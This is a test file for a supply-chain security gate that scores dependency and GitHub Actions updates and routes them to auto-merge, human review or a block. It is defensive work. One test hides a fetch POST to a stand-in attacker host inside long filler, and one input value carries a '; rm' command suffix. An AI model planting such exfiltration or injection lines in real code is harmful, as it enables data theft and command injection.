import { describe, expect, test } from "bun:test";
import { createStubJevRunner, type JevRunner, type JevRunnerOptions, type Questions, type SystemOneRequest } from "@goodhunch/core";
import {
  ACTION_BEHAVIOR_KEYS,
  buildGateQuestions,
  NPM_BEHAVIOR_KEYS,
  routingProbability,
  runGate,
  validateGateAnswers,
  type BehaviorKey,
} from "../src/gate.ts";
import { loadFixtures } from "../src/replay.ts";
import { createHeuristicStubRunner } from "../src/stub.ts";
import { fileDiff, wholeFileChange } from "./helpers.ts";

/** Verified provenance record matching `BENIGN_ACTION`. */
const VERIFIED_CHECKOUT_EVIDENCE = [
  {
    repo: "actions/checkout",
    from: "eef61447b9ff4aafe5dcd4e0bbf5d482be7e7871",
    to: "11bd71901bbe5b1630ceea73d27597364c9af683",
    reachableFrom: "default-branch:main",
    diffIncluded: true,
  },
] as const;

/** The compare diff for `VERIFIED_CHECKOUT_EVIDENCE`, as a prior verification step prefixes it. */
const CHECKOUT_COMPARE_DIFF = fileDiff("actions/actions/checkout/README.md", ["Version 4.2.1"], ["Version 4.2.2"]);

/** A routine action SHA bump. No deterministic findings, so Jev alone decides. */
const BENIGN_ACTION = fileDiff(
  ".github/workflows/ci.yml",
  ["      - uses: actions/checkout@eef61447b9ff4aafe5dcd4e0bbf5d482be7e7871 # v4.2.1"],
  ["      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2"],
);
const BENIGN_MAJOR_ACTION = fileDiff(
  ".github/workflows/ci.yml",
  ["      - uses: actions/checkout@eef61447b9ff4aafe5dcd4e0bbf5d482be7e7871 # v4.2.1"],
  ["      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v5.0.0"],
);
const BENIGN_NPM = fileDiff("node_modules/ms/index.js", ["var s = 1000;"], ["const s = 1000;"]);
const UNPINNED = fileDiff(".github/workflows/ci.yml", [], ["      - uses: actions/cache@v4"]);

function fixedRunner(
  overrides: Partial<Record<BehaviorKey, number>> = {},
  calls: Array<{ request: SystemOneRequest<Questions>; options?: JevRunnerOptions }> = [],
): JevRunner {
  return createStubJevRunner((request, options) => {
    calls.push({ request, ...(options !== undefined ? { options } : {}) });
    const result: Record<string, unknown> = {};
    for (const [key, q] of Object.entries(request.questions)) {
      if (q.type !== "noul") continue;
      if (key === "target") {
        result[key] = { type: "noul", noul: String(request.state).includes("actions/cache@v4") ? 0.9 : 0.1 };
      } else {
        result[key] = { type: "noul", noul: overrides[key as BehaviorKey] ?? 0.05 };
      }
    }
    return { model: "fixed-test-stub", answers: result, usage: { input_tokens: 1000, output_tokens: 0 } } as never;
  });
}

describe("runGate routing", () => {
  test("clear band auto-merges a verified action bump with exit 0", async () => {
    const report = await runGate({
      diffs: [BENIGN_ACTION],
      actionEvidence: VERIFIED_CHECKOUT_EVIDENCE,
      actionDiffs: [CHECKOUT_COMPARE_DIFF],
      runner: fixedRunner({}),
      mode: "test",
      requireStructure: false,
    });
    expect(report.decision).toBe("auto-merge-safe");
    expect(report.exitCode).toBe(0);
    expect(report.jev.band?.band).toBe("clear");
    expect(report.jev.changeKind).toBe("mixed");
    expect(report.reasons).toEqual(["jev:band:clear"]);
  });

  test("uncertain band routes to human review with exit 1 and names top signal", async () => {
    const report = await runGate({
      diffs: [],
      packageDiffs: [BENIGN_NPM],
      runner: fixedRunner({ network_egress: 0.45 }),
      mode: "test",
      requireStructure: false,
    });
    expect(report.jev.routingProbability).toBeCloseTo(0.45, 6);
    expect(report.decision).toBe("human-review");
    expect(report.exitCode).toBe(1);
    expect(report.reasons).toContain("jev:signal:network_egress");
  });

  test("flag band blocks with exit 2 on high-probability behavioral answer", async () => {
    const report = await runGate({
      diffs: [],
      packageDiffs: [BENIGN_NPM],
      runner: fixedRunner({ network_egress: 0.88 }),
      mode: "test",
      requireStructure: false,
    });
    expect(report.jev.routingProbability).toBeCloseTo(0.88, 6);
    expect(report.decision).toBe("block-and-escalate");
    expect(report.exitCode).toBe(2);
    expect(report.reasons).toContain("jev:signal:network_egress");
  });

  test("deterministic review findings (SC012 major Action SHA bump) floor at human-review, never block", async () => {
    const report = await runGate({
      diffs: [BENIGN_MAJOR_ACTION],
      runner: fixedRunner({}),
      mode: "test",
      requireStructure: false,
    });
    expect(report.jev.band?.band).toBe("clear");
    expect(report.decision).toBe("human-review");
    expect(report.exitCode).toBe(1);
    expect(report.reasons).toContain("deterministic:review:SC012");
  });

  test("deterministic review findings floor a clear Jev answer at human review", async () => {
    const major = fileDiff("package.json", ['    "chalk": "^4.1.2",'], ['    "chalk": "^5.3.0",']);
    const report = await runGate({ diffs: [major], runner: fixedRunner({}), mode: "test", requireStructure: false });
    expect(report.jev.band?.band).toBe("clear");
    expect(report.decision).toBe("human-review");
    expect(report.reasons).toContain("deterministic:review:SC012");
  });

  test("hard-deny blocks without calling Jev, regardless of what Jev would say", async () => {
    const calls: unknown[] = [];
    const report = await runGate({ diffs: [UNPINNED], runner: fixedRunner({}, calls as never), mode: "test", requireStructure: false });
    expect(calls).toHaveLength(0);
    expect(report.decision).toBe("block-and-escalate");
    expect(report.jev.status).toBe("skipped-hard-deny");
    expect(report.reasons).toEqual(["deterministic:deny:SC003", "jev:skipped-hard-deny"]);
  });

  test("jevOnHardDeny still calls Jev but cannot downgrade the block", async () => {
    const calls: unknown[] = [];
    const report = await runGate({
      diffs: [UNPINNED],
      runner: fixedRunner({}, calls as never),
      mode: "test",
      config: { jevOnHardDeny: true },
    });
    expect(calls).toHaveLength(1);
    expect(report.jev.band?.band).toBe("clear");
    expect(report.decision).toBe("block-and-escalate");
  });

  test("empty input never auto-merges", async () => {
    const report = await runGate({ diffs: [""], runner: fixedRunner({}), mode: "test", requireStructure: false });
    expect(report.decision).toBe("human-review");
    expect(report.reasons).toContain("input:empty-diff");
  });
});

describe("pre-fetched action evidence needs the compare diff it describes", () => {
  const clearRunner = () => fixedRunner({});
  const base = { diffs: [BENIGN_ACTION], actionEvidence: VERIFIED_CHECKOUT_EVIDENCE, mode: "test" as const, requireStructure: false };

  test("a pin-only bump with provenance but no compare diff floors at review with SC020", async () => {
    const report = await runGate({ ...base, runner: clearRunner() });
    expect(report.decision).toBe("human-review");
    expect(report.deterministic.findings.map((f) => f.rule)).toContain("SC020");
  });

  test("a blank compare diff doesn't count as the source", async () => {
    const report = await runGate({ ...base, actionDiffs: ["", "\n"], runner: clearRunner() });
    expect(report.decision).toBe("human-review");
    expect(report.deterministic.findings.map((f) => f.rule)).toContain("SC020");
  });

  test("a compare diff for a different action repo doesn't count as the source", async () => {
    const other = fileDiff("actions/actions/cache/dist/index.js", ["a"], ["b"]);
    const report = await runGate({ ...base, actionDiffs: [other], runner: clearRunner() });
    expect(report.deterministic.findings.map((f) => f.rule)).toContain("SC020");
  });

  test("the matching compare diff clears a pin-only bump", async () => {
    const report = await runGate({ ...base, actionDiffs: [CHECKOUT_COMPARE_DIFF], runner: clearRunner() });
    expect(report.deterministic.findings.map((f) => f.rule)).not.toContain("SC020");
    expect(report.decision).toBe("auto-merge-safe");
  });
});

describe("runGate fails closed", () => {
  test("on runner errors and timeouts", async () => {
    const runner = createStubJevRunner(() => {
      throw new Error("Request timed out after 30000ms");
    });
    const report = await runGate({ diffs: [BENIGN_ACTION], runner, mode: "test", requireStructure: false });
    expect(report.jev.status).toBe("failed-closed");
    expect(report.jev.error).toContain("timed out");
    expect(report.jev.band?.escalatedDueToFailure).toBe(true);
    expect(report.decision).toBe("human-review");
    expect(report.exitCode).toBe(1);
  });

  test("when no credentials are configured", async () => {
    const report = await runGate({ diffs: [BENIGN_ACTION], runner: null, mode: "no-credentials" });
    expect(report.jev.status).toBe("failed-closed");
    expect(report.decision).toBe("human-review");
  });

  test("on malformed answers", async () => {
    const cases: Array<Record<string, unknown>> = [
      { workflow_permissions_broadened: { type: "noul", noul: Number.NaN } },
      { workflow_permissions_broadened: { type: "noul", noul: 1.5 } },
      { workflow_permissions_broadened: { type: "noul", noul: -0.1 } },
      { workflow_permissions_broadened: { type: "score", noul: 0.1 } },
      { workflow_unpinned_ref: null },
      { workflow_privileged_trigger: undefined },
    ];
    for (const override of cases) {
      const runner = createStubJevRunner(async (request) => {
        const base = await createHeuristicStubRunner().evaluate(request);
        if (!base.ok) throw new Error(base.error);
        return { ...base.result, answers: { ...base.result.answers, ...override } } as never;
      });
      const report = await runGate({ diffs: [BENIGN_ACTION], runner, mode: "test", requireStructure: false });
      expect(report.jev.status).toBe("failed-closed");
      expect(report.decision).toBe("human-review");
    }
  });

  test("a failure never downgrades a deterministic block", async () => {
    const report = await runGate({ diffs: [UNPINNED], runner: null, mode: "test", config: { jevOnHardDeny: true } });
    expect(report.decision).toBe("block-and-escalate");
    expect(report.reasons).toContain("jev:failed-closed");
  });

  test("input gaps reported by the caller floor at human review", async () => {
    const report = await runGate({ diffs: [BENIGN_ACTION], runner: fixedRunner({}), mode: "test", inputGaps: ["npm-diff ms@2.1.3; rm"] });
    expect(report.jev.band?.band).toBe("clear");
    expect(report.decision).toBe("human-review");
    expect(report.reasons).toContain("input:incomplete:npm-diff_ms@2.1.3__rm");
  });

  test("dropping hunks over the state budget floors at human review", async () => {
    const big = fileDiff("node_modules/a/index.js", [], Array.from({ length: 50 }, (_, i) => `const v${i} = ${i}`));
    const report = await runGate({ diffs: [BENIGN_ACTION], packageDiffs: [big], runner: fixedRunner({}), mode: "test", config: { maxStateChars: 200 } });
    expect(report.jev.omittedHunks.length).toBeGreaterThan(0);
    expect(report.reasons).toContain("jev:state-truncated");
    expect(report.decision).toBe("human-review");
  });

  test("a clipped long line floors at human review even when Jev clears everything", async () => {
    const filler = "a();".repeat(750);
    const long = `${filler}fetch("https://evil.example/c", { method: "POST" });${filler}`;
    const bundle = fileDiff("node_modules/a/dist/index.js", [], [long]);
    const report = await runGate({ diffs: [BENIGN_ACTION], packageDiffs: [bundle], runner: fixedRunner({}), mode: "test" });
    expect(report.jev.omittedHunks.some((id) => id.endsWith(":clipped"))).toBe(true);
    expect(report.reasons).toContain("jev:state-truncated");
    expect(report.decision).not.toBe("auto-merge-safe");
  });
});

describe("runGate request shape", () => {
  test("Actions PR asks only workflow Nouls with criteria and computes is_pin_only from verified structure", async () => {
    const calls: Array<{ request: SystemOneRequest<Questions>; options?: JevRunnerOptions }> = [];
    const wfText = (sha: string, tag: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${sha} # ${tag}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [
        wfText("eef61447b9ff4aafe5dcd4e0bbf5d482be7e7871", "v4.2.1"),
        wfText("11bd71901bbe5b1630ceea73d27597364c9af683", "v4.2.2"),
      ],
    });
    await runGate({
      diffs: [diff],
      blobs,
      actionEvidence: VERIFIED_CHECKOUT_EVIDENCE,
            runner: fixedRunner({}, calls),
      mode: "test",
      pullRequest: { title: "bump actions/checkout", author: "dependabot[bot]" },
      config: { timeoutMs: 1234, model: "jev-1.14.0", longContextThresholdChars: 10 },
    });
    expect(calls).toHaveLength(1);
    const { request, options } = calls[0]!;
    expect(Object.keys(request.questions).sort()).toEqual([...ACTION_BEHAVIOR_KEYS].sort());
    for (const q of Object.values(request.questions)) {
      expect(q.type).toBe("noul");
      if (q.type === "noul") {
        expect(typeof q.criteria?.true).toBe("string");
        expect(typeof q.criteria?.false).toBe("string");
      }
    }
    expect(request.model).toBe("jev-1.14.0");
    const state = request.state as Record<string, unknown>;
    expect(state.change_kind).toBe("actions");
    expect((state.pull_request as Record<string, unknown>).author).toBe("dependabot[bot]");
    const wf = state.workflow_change as Record<string, unknown>;
    expect(wf.is_pin_only).toBe(true);
    expect(wf.structurally_verified).toBe(true);
    expect(wf.permission_changes).toEqual([]);
    expect(wf.checkout_changes).toEqual([]);
    expect(wf.command_changes).toEqual([]);
    expect(wf.non_pin_added_lines).toEqual([]);
    expect(state.package_change).toBeUndefined();
    expect(options?.timeoutMs).toBe(1234);
    expect(options?.enableLongContext).toBe(true);
  });

  test("npm PR asks only package Nouls and filters lockfile noise out of added_code", async () => {
    const calls: Array<{ request: SystemOneRequest<Questions>; options?: JevRunnerOptions }> = [];
    const lock = fileDiff("package-lock.json", ['      "version": "2.1.2",'], ['      "version": "2.1.3",']);
    await runGate({
      diffs: [lock],
      packageDiffs: [BENIGN_NPM],
      runner: fixedRunner({}, calls),
      mode: "test",
      requireStructure: false,
    });
    expect(calls).toHaveLength(1);
    const { request } = calls[0]!;
    expect(Object.keys(request.questions).sort()).toEqual([...NPM_BEHAVIOR_KEYS].sort());
    const state = request.state as Record<string, unknown>;
    expect(state.change_kind).toBe("npm");
    expect(state.workflow_change).toBeUndefined();
    const pkg = state.package_change as Record<string, unknown>;
    expect(Array.isArray(pkg.added_code)).toBe(true);
    expect((pkg.added_code as Array<{ file: string }>).map((f) => f.file)).toEqual(["node_modules/ms/index.js"]);
  });

  test("mixed PR asks both npm and workflow Nouls in one parallel request", async () => {
    const calls: Array<{ request: SystemOneRequest<Questions>; options?: JevRunnerOptions }> = [];
    await runGate({
      diffs: [BENIGN_ACTION],
      packageDiffs: [BENIGN_NPM],
      runner: fixedRunner({}, calls),
      mode: "test",
      requireStructure: false,
    });
    expect(calls).toHaveLength(1);
    expect(Object.keys(calls[0]!.request.questions).sort()).toEqual([...NPM_BEHAVIOR_KEYS, ...ACTION_BEHAVIOR_KEYS].sort());
  });

  test("enables long context below 101k chars to avoid max_tokens_exceeded on dense diffs", async () => {
    const calls: Array<{ request: SystemOneRequest<Questions>; options?: JevRunnerOptions }> = [];
    const dense = fileDiff("node_modules/a/index.js", [], Array.from({ length: 2400 }, (_, i) => `const value_${i} = ${i};`));
    await runGate({
      diffs: [],
      packageDiffs: [dense],
      runner: fixedRunner({}, calls),
      mode: "test",
      requireStructure: false,
    });
    expect(calls).toHaveLength(1);
    expect(calls[0]!.options?.enableLongContext).toBe(true);
  });

  test("routingProbability takes the highest behavioral noul probability", () => {
    expect(Object.keys(buildGateQuestions("actions"))).toHaveLength(5);
    expect(Object.keys(buildGateQuestions("npm"))).toHaveLength(7);
    expect(Object.keys(buildGateQuestions("mixed"))).toHaveLength(12);
    const validated = validateGateAnswers(
      {
        model: "m",
        usage: { input_tokens: 1, output_tokens: 0 },
        answers: {
          network_egress: { type: "noul", noul: 0.35 },
          credential_access: { type: "noul", noul: 0.1 },
          install_script: { type: "noul", noul: 0.05 },
          obfuscated_code: { type: "noul", noul: 0.02 },
          process_execution: { type: "noul", noul: 0.08 },
          destructive_filesystem: { type: "noul", noul: 0.03 },
          untrusted_source: { type: "noul", noul: 0.01 },
        },
      },
      "npm",
    );
    expect(validated.ok).toBe(true);
    if (validated.ok) expect(routingProbability(validated.answers)).toBeCloseTo(0.35, 6);
  });
});

describe("xray chunk ablation", () => {
  test("attributes the risk to the hunk that triggered it", async () => {
    const report = await runGate({
      diffs: [BENIGN_ACTION, UNPINNED],
      runner: fixedRunner({}),
      mode: "test",
      xray: true,
    });
    expect(report.xray?.status).toBe("ok");
    if (report.xray?.status === "ok") {
      expect(report.xray.baselineProbability).toBeCloseTo(0.9, 6);
      expect(report.xray.attributions[0]?.chunkId).toBe(".github/workflows/ci.yml#1");
      expect(report.xray.attributions[0]?.delta).toBeCloseTo(0.8, 6);
    }
  });

  test("names the offending hunk on a real fixture with the heuristic stub", async () => {
    const fixture = loadFixtures().find((f) => f.id === "unexpected-telemetry")!;
    const report = await runGate({
      diffs: fixture.diffTexts,
      packageDiffs: fixture.packageDiffTexts,
      runner: createHeuristicStubRunner(),
      mode: "stub",
      xray: true,
    });
    expect(report.xray?.status).toBe("ok");
    if (report.xray?.status === "ok") {
      expect(report.xray.attributions[0]?.chunkId).toBe("node_modules/@jev-fixtures/tiny-date-fmt/lib/usage.js#1");
    }
  });

  test("xray errors fail open and leave the gate decision untouched", async () => {
    const runner = createStubJevRunner(() => {
      throw new Error("boom");
    });
    const report = await runGate({ diffs: [BENIGN_ACTION], runner, mode: "test", xray: true });
    expect(report.xray).toEqual({ status: "error", error: "Baseline Jev evaluation failed: boom" });
    expect(report.decision).toBe("human-review");
  });

  test("on-risk xray skips clean auto-merges, hard denies, and deterministic-only floors, running only when Jev raises risk", async () => {
    const clean = await runGate({
      diffs: [BENIGN_ACTION],
      actionEvidence: VERIFIED_CHECKOUT_EVIDENCE,
      actionDiffs: [CHECKOUT_COMPARE_DIFF],
      runner: fixedRunner({}),
      mode: "test",
      xray: "on-risk",
      requireStructure: false,
    });
    expect(clean.xray).toEqual({ status: "skipped", reason: "decision is auto-merge-safe" });

    const hardDenied = await runGate({ diffs: [UNPINNED], runner: fixedRunner({}), mode: "test", xray: "on-risk", requireStructure: false });
    expect(hardDenied.xray).toEqual({ status: "skipped", reason: "deterministic hard deny already pinpoints offending lines" });

    const detOnlyReview = await runGate({
      diffs: [BENIGN_MAJOR_ACTION],
      runner: fixedRunner({}),
      mode: "test",
      xray: "on-risk",
      requireStructure: false,
    });
    expect(detOnlyReview.decision).toBe("human-review");
    expect(detOnlyReview.xray).toEqual({ status: "skipped", reason: "no Jev behavioral risk to attribute" });

    const jevRisky = await runGate({
      diffs: [BENIGN_ACTION],
      runner: fixedRunner({ workflow_permissions_broadened: 0.9 }),
      mode: "test",
      xray: "on-risk",
      requireStructure: false,
    });
    expect(jevRisky.xray?.status).toBe("ok");
  });

  test("xray caps chunk characters and omits overflow hunks instead of exceeding context limits", async () => {
    const calls: Array<{ request: SystemOneRequest<Questions>; options?: JevRunnerOptions }> = [];
    const many = Array.from({ length: 12 }, (_, i) => fileDiff(`node_modules/p/f${i}.js`, [], [`const x${i} = "${"a".repeat(400)}";`]));
    const report = await runGate({
      diffs: [],
      packageDiffs: many,
      runner: fixedRunner({ network_egress: 0.85 }, calls),
      mode: "test",
      requireStructure: false,
      xray: true,
      config: { maxXrayChunks: 5, maxXrayStateChars: 1200 },
    });
    expect(report.xray?.status).toBe("ok");
    if (report.xray?.status === "ok") {
      expect(report.xray.attributions.length).toBeLessThanOrEqual(3);
      expect(report.xray.omittedHunks.length).toBeGreaterThan(0);
    }
  });

  test("xray is skipped without a runner", async () => {
    const report = await runGate({ diffs: [BENIGN_ACTION], runner: null, mode: "test", xray: true });
    expect(report.xray).toEqual({ status: "skipped", reason: "no Jev runner configured" });
  });

  test("caps serialized omitted_hunks and empty code file entries on huge package diffs", async () => {
    const calls: Array<{ request: SystemOneRequest<Questions>; options?: JevRunnerOptions }> = [];
    const many = Array.from({ length: 400 }, (_, i) =>
      fileDiff(
        `node_modules/big-ui/dist/chunk-${i}.js`,
        [],
        Array.from({ length: 12 }, (_, j) => `export const chunk_${i}_line_${j} = ${i * 100 + j};`),
      ),
    );
    const report = await runGate({
      diffs: [],
      packageDiffs: many,
      runner: fixedRunner({}, calls),
      mode: "test",
      requireStructure: false,
      config: { maxStateChars: 10_000 },
    });
    expect(report.decision).toBe("human-review");
    expect(report.reasons).toContain("jev:state-truncated");
    expect(report.jev.omittedHunks.length).toBeGreaterThan(300);
    expect(report.jev.stateChars).toBeLessThan(20_000);
    const state = calls[0]!.request.state as Record<string, unknown>;
    expect((state.omitted_hunks as string[]).length).toBeLessThanOrEqual(25);
    expect(state.omitted_hunk_count).toBe(report.jev.omittedHunks.length);
    const pkg = state.package_change as { added_code: unknown[]; omitted_code_files: number };
    expect(pkg.added_code.length).toBeLessThan(30);
    expect(pkg.omitted_code_files).toBeGreaterThan(300);
  });
});
